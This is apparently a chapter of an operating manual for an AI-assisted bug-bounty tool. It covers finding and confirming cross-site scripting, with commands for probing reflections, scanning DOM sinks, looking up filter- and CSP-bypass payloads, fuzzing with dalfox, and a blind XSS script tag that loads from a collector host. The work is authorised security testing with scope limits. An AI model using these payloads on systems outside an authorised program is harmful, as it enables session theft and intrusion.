# 09 · Tools & commands

All of these are scope-checked and route through Caido with `$HACKBOT_BB_HEADER` at `$HACKBOT_RPS`.

## 1. Map reflections — bin/xss-probe
```bash
bin/xss-probe -f findings/recon/<apex>/buckets/xss.txt --max 200        # recon's xss bucket
bin/xss-probe "https://app.acme.com/search?q=1&lang=en" --guess --headers
jq -c 'select(.verdicts|tostring|test("LIKELY"))' findings/xss/probe.jsonl   # what to work first
```
It uses at most 2 GETs per param: a canary (does it reflect?), then a char probe
(`< > " ' \` \ ( ) { } $ ; / =`). The output has the contexts
(`html-text`, `attr-double:href(dangerous-attr)@a`, `js-string-single`, `rcdata(textarea)`, …),
the surviving/encoded chars, a CSP summary, X-Frame-Options, and a verdict. Then build the
breakout from chapter 02.

## 2. Map DOM flows — bin/dom-xss-scan
```bash
bin/dom-xss-scan -f findings/recon/<apex>/live.txt --max 40
bin/dom-xss-scan "https://app.acme.com/#/dashboard" --headful        # watch it
jq -c 'select(.kind=="SINK-HIT")' findings/xss/dom.jsonl
jq -c 'select(.kind=="message-listener" and .checksOrigin==false)' findings/xss/dom.jsonl
```
Sources: query params, hash (`#x`, `#/x`), window.name, referrer, postMessage (3 shapes).
Hooks: innerHTML/outerHTML/insertAdjacentHTML/document.write/createContextualFragment/
setHTMLUnsafe/eval/Function/setTimeout(string)/script.src/text/textContent/iframe src+srcdoc/
a.href/form.action/location.assign/replace/window.open/setAttribute(on*,href,src,…)/jQuery sinks.
Each hit shows the value as it arrived (so you see which chars survived) and the stack.
Limitations: it doesn't log in (run it on the authenticated pages via Playwright MCP
manually, see below), and it doesn't follow SPA clicks. Re-run it per interesting route.

## 2b. Query the corpus — bin/xss-gadgets (offline; corpus via bin/xss-corpus)
```bash
bin/xss-gadgets csp --file findings/xss/headers-<host>.txt        # save headers from Caido first
bin/xss-gadgets csp "script-src 'self' https://cdnjs.cloudflare.com; object-src 'none'"
bin/xss-gadgets events --auto --tag input                         # auto-firing handlers for a tag
bin/xss-gadgets events --auto --browser chrome --grep 'toggle|visibility|scroll'
bin/xss-gadgets payloads --avoid '()' --max-len 80                # no-parentheses payloads
bin/xss-gadgets payloads --cat waf_bypass_global_obj --context js_string_single
bin/xss-gadgets payloads --cat dangling_markup                    # also: polyglot, math_ml, protocols,
                                                                  # encodings, hoisting, consuming_tags, special_tags...
bin/xss-gadgets angular 1.7.7 --csp      # sandbox escapes for that version that also beat CSP
bin/xss-gadgets vue 2 · gadgets knockout · gadgets --mitigation strict-dynamic
bin/xss-gadgets pp jquery lodash         # prototype-pollution sources + gadgets for those libs
bin/xss-gadgets leaks frame · leaks --show navigations
bin/xss-gadgets search 'srcdoc|ontoggle' --json | jq length
```
Everything returns the exact vector to adapt. Always minimise: pick the shortest vector that
survives the chars `xss-probe` reported, in the browser the program supports.

## 3. Verify in a real browser — Playwright MCP (goes through Caido)
`browser_navigate` to the payload URL → `browser_handle_dialog` (alert appears = proof) →
`browser_take_screenshot` → `browser_console_messages`. For authenticated stored XSS:
log in with the human-provided test account via `browser_fill_form` (credentials from
env, never typed into notes). For postMessage/window.name PoCs, serve the attacker page
locally (`python3 -m http.server --bind 127.0.0.1`) and open it in the MCP browser.

## 4. Fuzz a confirmed reflection — dalfox (optional, install via `go install github.com/hahwul/dalfox/v2@latest`)
```bash
dalfox url "https://app.acme.com/search?q=1" -p q --proxy "http://$CAIDO_PROXY" \
  -H "$HACKBOT_BB_HEADER" --delay $((1000 / ${HACKBOT_RPS:-2})) --skip-bav --silence
```
Only on endpoints xss-probe already flagged. Never use mass mode across recon output
(noisy, WAF bans, and the program may consider it scanning abuse). Add `--blind $XSS_COLLECTOR`
only where blind XSS is allowed.

## 5. Manual iteration — Caido
`bin/caido send <url>` for one-off requests, Caido Replay for iterating on payloads.
Keep a minimal request count per endpoint.

## 6. Blind XSS
Payload template (with the human's collector only):
`"><script src="$XSS_COLLECTOR/<unique-id>"></script>`, with variants for attribute and JS
contexts. Record `unique-id → field/endpoint` in the KB notes.

## 7. Recon hand-off files you consume
`findings/recon/<apex>/buckets/xss.txt` (param names that often reflect), `params.txt`,
`urls.crawl.txt`, `endpoints.jsonl` (live endpoints with content-types), `js.endpoints*.txt`,
`tech.txt` (framework versions → chapters 03/05), `js/` (downloaded JS: grep for sinks
`innerHTML|outerHTML|insertAdjacentHTML|document.write|eval\(|new Function|\.html\(|dangerouslySetInnerHTML|v-html|bypassSecurityTrust|addEventListener\(.message`).
